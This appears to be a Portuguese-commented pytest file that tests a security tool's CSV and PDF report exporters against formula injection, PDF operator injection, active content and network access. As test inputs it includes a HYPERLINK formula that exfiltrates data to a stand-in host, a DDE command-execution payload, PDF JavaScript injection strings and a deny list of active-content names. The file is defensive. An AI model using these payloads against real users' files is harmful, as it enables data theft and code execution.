"""Exportação CSV e relatório PDF: injeção, estrutura, paginação e ausência de rede."""

from __future__ import annotations

import ast
import builtins
import csv
import hashlib
import io
import os
import re
import shutil
import socket
import subprocess
import zlib
from dataclasses import replace
from datetime import UTC, datetime
from decimal import Decimal
from pathlib import Path
from typing import Any

import pytest

from perimetro.reports import ttf
from perimetro.reports.csv_export import HEADER, render_csv
from perimetro.reports.data import Export, FindingRow
from perimetro.reports.pdf import COLUMNS, FONTS, fit, pdf_string, render_pdf, to_winansi

AT = datetime(2026, 12, 14, 23, 50, tzinfo=UTC)
SRC = Path(__file__).resolve().parents[1] / "src" / "perimetro" / "reports"


def row(**kw: Any) -> FindingRow:
    base: dict[str, Any] = {
        "tier": "P1",
        "score": Decimal("97.5"),
        "cve": "CVE-2024-3400",
        "rule": None,
        "confidence": "validado",
        "status": "aberto",
        "epss": Decimal("0.94"),
        "cvss": Decimal("10.0"),
        "kev": True,
        "first_seen": AT,
        "last_seen": AT,
        "hostname": "vpn.exemplo.pt",
        "ip": "192.0.2.10",
        "port": 443,
        "protocol": "tcp",
        "service": "https",
        "product": "nginx",
        "version": "1.18.0",
    }
    base.update(kw)
    return FindingRow(**base)


def export(*rows: FindingRow, org: str = "Exemplo, Lda.", truncated: bool = False) -> Export:
    return Export(organization=org, generated_at=AT, rows=rows, truncated=truncated)


# Valores que um alvo controla (banners, cabeçalhos) e tentam ser fórmulas.
FORMULAS = [
    '=HYPERLINK("http://evil.invalid/?x="&A1,"clique")',
    "+cmd|' /C calc'!A0",
    "-2+3",
    "@SUM(1+1)",
    "\t=1+1",
    "\r=1+1",
    " =1+1",
    "\uff1d1+1",
    "\uff0b1",
    "\uff0d1",
    "\uff20x",
]


# --- CSV ----------------------------------------------------------------------------


def _parse_csv(data: bytes) -> list[list[str]]:
    assert data.startswith(b"\xef\xbb\xbf")
    text = data.decode("utf-8")[1:]
    return list(csv.reader(io.StringIO(text, newline=""), delimiter=";"))


def test_csv_header_and_values() -> None:
    rows = _parse_csv(render_csv(export(row())))
    assert rows[0] == list(HEADER)
    record = dict(zip(rows[0], rows[1], strict=True))
    assert record["prioridade"] == "P1"
    assert record["kev"] == "sim"
    assert record["host"] == "vpn.exemplo.pt"
    assert record["porta"] == "443"
    assert record["ultima_detecao"] == "2026-12-14T23:50:00+00:00"
    assert len(rows) == 2


@pytest.mark.parametrize("payload", FORMULAS)
def test_csv_neutralises_formulas_in_every_field(payload: str) -> None:
    text_fields = ("hostname", "service", "product", "version", "rule", "status", "confidence")
    evil = row(**{f: payload for f in text_fields})
    rows = _parse_csv(render_csv(export(evil)))
    for cell in rows[1]:
        assert not cell.startswith(
            ("=", "+", "-", "@", "\t", "\r", "\uff1d", "\uff0b", "\uff0d", "\uff20")
        ), cell


def test_csv_structure_survives_separators_quotes_and_newlines() -> None:
    evil = row(product='a;b"c\nd\r\ne', version='"";;"')
    data = render_csv(export(evil, row()))
    rows = _parse_csv(data)
    assert len(rows) == 3
    assert all(len(r) == len(HEADER) for r in rows)
    record = dict(zip(rows[0], rows[1], strict=True))
    # Os controlos são removidos; o resto fica literal, dentro das aspas.
    assert record["produto"] == 'a;b"c d e'
    assert b"\n" not in data.replace(b"\r\n", b"")


def test_csv_marks_truncation() -> None:
    rows = _parse_csv(render_csv(export(row(), truncated=True)))
    assert rows[-1][0].startswith("# truncado")


# --- PDF: escrita segura de strings --------------------------------------------------


def test_pdf_string_escapes_delimiters_and_drops_controls() -> None:
    assert pdf_string("a(b)c\\d") == b"(a\\(b\\)c\\\\d)"
    assert pdf_string("x\ny\r\x00z\x1b[31m!") == b"(x y z!)"
    assert pdf_string("\u202eevil") == b"(evil)"
    assert to_winansi("ção · — …") == "ção · — …".encode("cp1252")
    assert to_winansi("漢字🙂") == b"???"


def test_fit_truncates_to_exact_width() -> None:
    assert fit("curto", 10) == "curto"
    cut = fit("x" * 50, 10)
    assert len(cut) == 10 and cut.endswith("…")


def _streams(pdf: bytes) -> list[bytes]:
    """Conteúdo das páginas (os streams das fontes têm /Length1 e ficam de fora)."""
    out = []
    for match in re.finditer(rb"/Length (\d+) /Filter /FlateDecode >>\nstream\n", pdf):
        start = match.end()
        out.append(zlib.decompress(pdf[start : start + int(match.group(1))]))
    return out


_page_streams = _streams


def _font_streams(pdf: bytes) -> list[bytes]:
    out = []
    pattern = rb"/Length (\d+) /Filter /FlateDecode /Length1 (\d+) >>\nstream\n"
    for match in re.finditer(pattern, pdf):
        start = match.end()
        data = zlib.decompress(pdf[start : start + int(match.group(1))])
        assert len(data) == int(match.group(2))
        out.append(data)
    return out


def _tokens(stream: bytes) -> tuple[list[bytes], list[bytes]]:
    """Tokenizador mínimo do conteúdo: devolve (operadores, strings)."""
    ops: list[bytes] = []
    strings: list[bytes] = []
    i = 0
    while i < len(stream):
        c = stream[i : i + 1]
        if c == b"(":
            depth, i, buf = 1, i + 1, bytearray()
            while depth:
                ch = stream[i : i + 1]
                if ch == b"\\":
                    buf += stream[i + 1 : i + 2]
                    i += 2
                    continue
                if ch == b"(":
                    depth += 1
                elif ch == b")":
                    depth -= 1
                    if depth == 0:
                        i += 1
                        break
                buf += ch
                i += 1
            strings.append(bytes(buf))
            continue
        match = re.match(rb"[A-Za-z]+|/[A-Za-z0-9]+|-?[0-9.]+|\s+", stream[i:])
        assert match is not None, stream[i : i + 20]
        token = match.group(0)
        if token[:1].isalpha():
            ops.append(token)
        i += len(token)
    return ops, strings


# Os únicos grupos de operadores que o escritor emite: texto, retângulo e linha.
_GROUPS = (
    [b"BT", b"Tf", b"rg", b"Td", b"Tj", b"ET"],
    [b"rg", b"re", b"f"],
    [b"RG", b"w", b"m", b"l", b"S"],
)


def assert_only_known_operators(stream: bytes) -> None:
    ops, strings = _tokens(stream)
    i = texts = 0
    while i < len(ops):
        for group in _GROUPS:
            if ops[i : i + len(group)] == group:
                i += len(group)
                texts += group[0] == b"BT"
                break
        else:
            raise AssertionError(ops[i : i + 6])
    # Cada string pertence a um Tj: nenhum dado fora de uma string de texto.
    assert texts == len(strings)


INJECTIONS = [
    ") Tj ET BT /F1 99 Tf 0 0 Td (pwned",
    "\\) Tj ET (",
    "((((",
    "))))",
    "\\",
    "endstream endobj 9 0 obj << /S /JavaScript /JS (app.alert(1)) >>",
    "x\n) Tj\nET",
]


@pytest.mark.parametrize("payload", INJECTIONS)
def test_pdf_data_cannot_inject_operators(payload: str) -> None:
    evil = row(hostname=payload, product=payload, version=payload, rule=payload, cve=None)
    pdf = render_pdf(export(evil, org=payload))
    for stream in _page_streams(pdf):
        assert_only_known_operators(stream)
    # Fora dos streams comprimidos não há nenhum dado: o payload não aparece em claro.
    assert b"JavaScript" not in pdf and b"pwned" not in pdf


FORBIDDEN_NAMES = [
    b"/JavaScript",
    b"/JS",
    b"/OpenAction",
    b"/AA",
    b"/URI",
    b"/Launch",
    b"/GoToR",
    b"/SubmitForm",
    b"/EmbeddedFile",
    b"/AcroForm",
    b"/Annots",
    b"/XObject",
    b"/RichMedia",
    b"/FontFile3",
    b"/Type1",
    b"/Type3",
]


def _without_streams(pdf: bytes) -> bytes:
    return re.sub(rb"stream\n.*?\nendstream", b"stream endstream", pdf, flags=re.DOTALL)


def test_pdf_structure_xref_and_no_active_content() -> None:
    pdf = render_pdf(export(row(), row(tier="P3", cve=None, rule="git-config")))
    assert pdf.startswith(b"%PDF-1.7\n")
    assert pdf.endswith(b"%%EOF\n")
    startxref = int(re.findall(rb"startxref\n(\d+)\n", pdf)[-1])
    assert pdf[startxref:].startswith(b"xref\n")
    entries = re.findall(rb"(\d{10}) 00000 n \n", pdf[startxref:])
    for number, offset in enumerate(entries, start=1):
        assert pdf[int(offset) :].startswith(b"%d 0 obj\n" % number)
    size = int(re.search(rb"/Size (\d+)", pdf).group(1))  # type: ignore[union-attr]
    assert size == len(entries) + 1
    skeleton = _without_streams(pdf)
    for name in FORBIDDEN_NAMES:
        assert name not in skeleton, name
    # Só as três fontes fixadas, TrueType, embutidas byte a byte como no ficheiro original.
    assert skeleton.count(b"/Type /Font ") == 3
    assert skeleton.count(b"/Subtype /TrueType") == 3
    assert skeleton.count(b"/FontFile2 ") == 3
    # Não simbólicas (32); a monoespaçada tem também FixedPitch (1).
    assert skeleton.count(b"/Flags 32 ") == 2 and skeleton.count(b"/Flags 33 ") == 1
    embedded = {hashlib.sha256(f).hexdigest() for f in _font_streams(pdf)}
    assert embedded == {digest for _, digest in ttf.PINNED.values()}


def test_pdf_paginates_and_counts_pages() -> None:
    rows = [row(hostname=f"h{i:04d}.exemplo.pt", port=1000 + i) for i in range(230)]
    pdf = render_pdf(export(*rows))
    count = int(re.search(rb"/Count (\d+)", pdf).group(1))  # type: ignore[union-attr]
    assert count == len(_streams(pdf)) >= 4
    texts = b"".join(b"".join(_tokens(s)[1]) for s in _streams(pdf))
    for i in range(230):
        assert b"h%04d.exemplo.pt" % i in texts
    assert b"P\xe1gina %d de %d" % (count, count) in texts


def test_pdf_columns_fit_the_page() -> None:
    long = "a" * 400
    pdf = render_pdf(export(row(hostname=long, product=long, version=long, ip="2001:db8::1")))
    width = sum(w for _, w in COLUMNS) + 2 * (len(COLUMNS) - 1)
    mono = FONTS["F3"]
    assert mono.fixed_pitch and set(mono.widths) == {600}  # a truncação conta com isto
    assert width * 7.5 * 0.6 <= 842 - 2 * 36
    texts = [t for s in _streams(pdf) for t in _tokens(s)[1]]
    assert all(len(t) <= width for t in texts if t.startswith(b"P1 "))
    assert any(b"[2001:db8::1]:443/tcp" in t for t in texts)


def test_pdf_empty_and_truncated_notes() -> None:
    texts = b"".join(_tokens(s)[1][0] for s in _streams(render_pdf(export())))
    assert texts  # tem pelo menos o título
    empty = b"".join(b"".join(_tokens(s)[1]) for s in _streams(render_pdf(export())))
    assert b"Sem achados registados." in empty
    trunc = b"".join(
        b"".join(_tokens(s)[1]) for s in _streams(render_pdf(export(row(), truncated=True)))
    )
    assert b"Use a exporta\xe7\xe3o CSV" in trunc


def test_pdf_is_deterministic() -> None:
    e = export(row(), row(port=8443))
    assert render_pdf(e) == render_pdf(e)
    assert render_pdf(e) != render_pdf(replace(e, organization="Outra"))


def test_pdf_is_readable_by_poppler(tmp_path: Path) -> None:
    # No CI o poppler-utils é instalado e o teste é obrigatório; localmente é opcional.
    if shutil.which("pdftotext") is None:
        if os.environ.get("CI"):
            pytest.fail("pdftotext em falta no CI")
        pytest.skip("poppler-utils não instalado")
    rows = [row(hostname=f"h{i}.exemplo.pt") for i in range(120)]
    path = tmp_path / "r.pdf"
    path.write_bytes(render_pdf(export(*rows, org="Organização Ótima, Lda.")))
    exe = shutil.which("pdftotext")
    assert exe is not None
    result = subprocess.run(  # noqa: S603 - ferramenta de teste, argumentos fixos
        [exe, "-layout", str(path), "-"], capture_output=True, check=True, timeout=30
    )
    assert b"Syntax Error" not in result.stderr and b"Error" not in result.stderr
    text = result.stdout.decode("utf-8")
    assert "Organização: Organização Ótima, Lda." in text
    assert "Relatório de exposição externa" in text
    assert "h119.exemplo.pt" in text
    assert re.search(r"Página 1 de \d+", text)


# --- Sem rede e sem ficheiros -------------------------------------------------------


def test_rendering_uses_no_network_and_no_files(monkeypatch: pytest.MonkeyPatch) -> None:
    def blocked(*_: Any, **__: Any) -> Any:
        raise AssertionError("acesso a rede ou ficheiros durante a geração")

    monkeypatch.setattr(socket, "socket", blocked)
    monkeypatch.setattr(socket, "create_connection", blocked)
    monkeypatch.setattr(socket, "getaddrinfo", blocked)
    monkeypatch.setattr(builtins, "open", blocked)
    monkeypatch.setattr(io, "open", blocked)
    e = export(row(product="http://169.254.169.254/latest/meta-data/"), row(port=80))
    assert render_pdf(e).startswith(b"%PDF")
    assert render_csv(e).startswith(b"\xef\xbb\xbf")


ALLOWED_IMPORTS = {
    "__future__",
    "collections",
    "hashlib",
    "importlib",
    "struct",
    "collections.abc",
    "csv",
    "dataclasses",
    "datetime",
    "decimal",
    "io",
    "textwrap",
    "typing",
    "zlib",
    "perimetro.core.sanitize",
    "perimetro.db.session",
    "perimetro.reports",
    "perimetro.reports.data",
    "perimetro.reports.pdf",
    "perimetro.reports.compliance",
}


def test_report_modules_import_nothing_that_can_reach_the_network() -> None:
    for path in SRC.glob("*.py"):
        tree = ast.parse(path.read_text(encoding="utf-8"))
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                names = [a.name for a in node.names]
            elif isinstance(node, ast.ImportFrom):
                names = [node.module or ""]
            else:
                continue
            for name in names:
                assert name in ALLOWED_IMPORTS, f"{path.name}: {name}"


def test_preformatted_rows_keep_alignment_but_never_controls() -> None:
    assert to_winansi("a\nb\x85c  d\u0000", collapse=False) == b"a b c  d "
    pdf = render_pdf(export(row(), row(hostname="outro.exemplo.pt", tier="P2")))
    texts = [t for s in _streams(pdf) for t in _tokens(s)[1]]
    header = next(t for t in texts if t.startswith(b"Prio "))
    column = header.index(b"Host")
    rows = [t for t in texts if t[:2] in (b"P1", b"P2") and b"exemplo.pt" in t]
    assert len(rows) == 2
    assert {r.index(b"vpn.exemplo.pt") if b"vpn" in r else r.index(b"outro") for r in rows} == {
        column
    }


def test_long_organization_name_is_truncated() -> None:
    pdf = render_pdf(export(row(), org="W" * 200))
    texts = [t for s in _streams(pdf) for t in _tokens(s)[1]]
    line = next(t for t in texts if t.startswith(b"Organiza"))
    assert line.startswith("Organização: ".encode("cp1252") + b"W" * 79 + b"\x85 |")
